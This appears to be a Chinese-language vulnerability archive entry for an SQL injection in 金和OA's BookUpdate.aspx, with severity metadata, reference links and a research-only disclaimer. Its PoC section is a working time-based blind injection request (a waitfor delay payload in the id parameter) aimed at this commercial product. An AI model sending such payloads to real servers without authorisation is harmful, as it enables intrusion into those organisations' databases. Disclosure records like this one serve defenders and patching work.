---
title: 金和OA BookUpdate.aspx SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 金和
product: 金和OA
published: '2025-10-22'
poc: Public
language: http
source: https://vip.vulbox.com/detail/1980891915511533568
biupoc_url: https://poc.biu.life/ti/6-04xltEa1I5UxEILeP3ijwc74t7pUtilheAIy_Q_Z_2srnZD6dfSFNIVgvvUqpZmrKD8WfdsModH2XH1Ow8VNI
references:
- https://mrxn.net/jswz/Jhsoft-BookUpdate-sqli.html
- https://www.xtcaq.com/nd.jsp?id=10052
- https://cn-sec.com/archives/4602646.html
- https://buaq.net/go-370922.html
- https://www.wlaqsys.com/web2-2
- https://mrxn.net/tag/sql%E6%B3%A8%E5%85%A5/page/6
---

# 金和OA BookUpdate.aspx SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/6-04xltEa1I5UxEILeP3ijwc74t7pUtilheAIy_Q_Z_2srnZD6dfSFNIVgvvUqpZmrKD8WfdsModH2XH1Ow8VNI) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：金和OA
- **收录日期**：2025-10-22
- **PoC 状态**：Public

## 描述

金和OA BookUpdate.aspx SQL注入漏洞

## PoC

```http
GET /c6/Jhsoft.Web.AddressBook/BookUpdate.aspx/?id=1%27waitfor+delay%270%3A0%3A5%27-- HTTP/1.1
```

独立文件：[`pocs/2025/2025_金和oa-bookupdate-aspx-sql注入漏洞.http`](../../pocs/2025/2025_金和oa-bookupdate-aspx-sql注入漏洞.http)


## 参考链接

- 来源：https://vip.vulbox.com/detail/1980891915511533568
- https://mrxn.net/jswz/Jhsoft-BookUpdate-sqli.html
- https://www.xtcaq.com/nd.jsp?id=10052
- https://cn-sec.com/archives/4602646.html
- https://buaq.net/go-370922.html
- https://www.wlaqsys.com/web2-2
- https://mrxn.net/tag/sql%E6%B3%A8%E5%85%A5/page/6
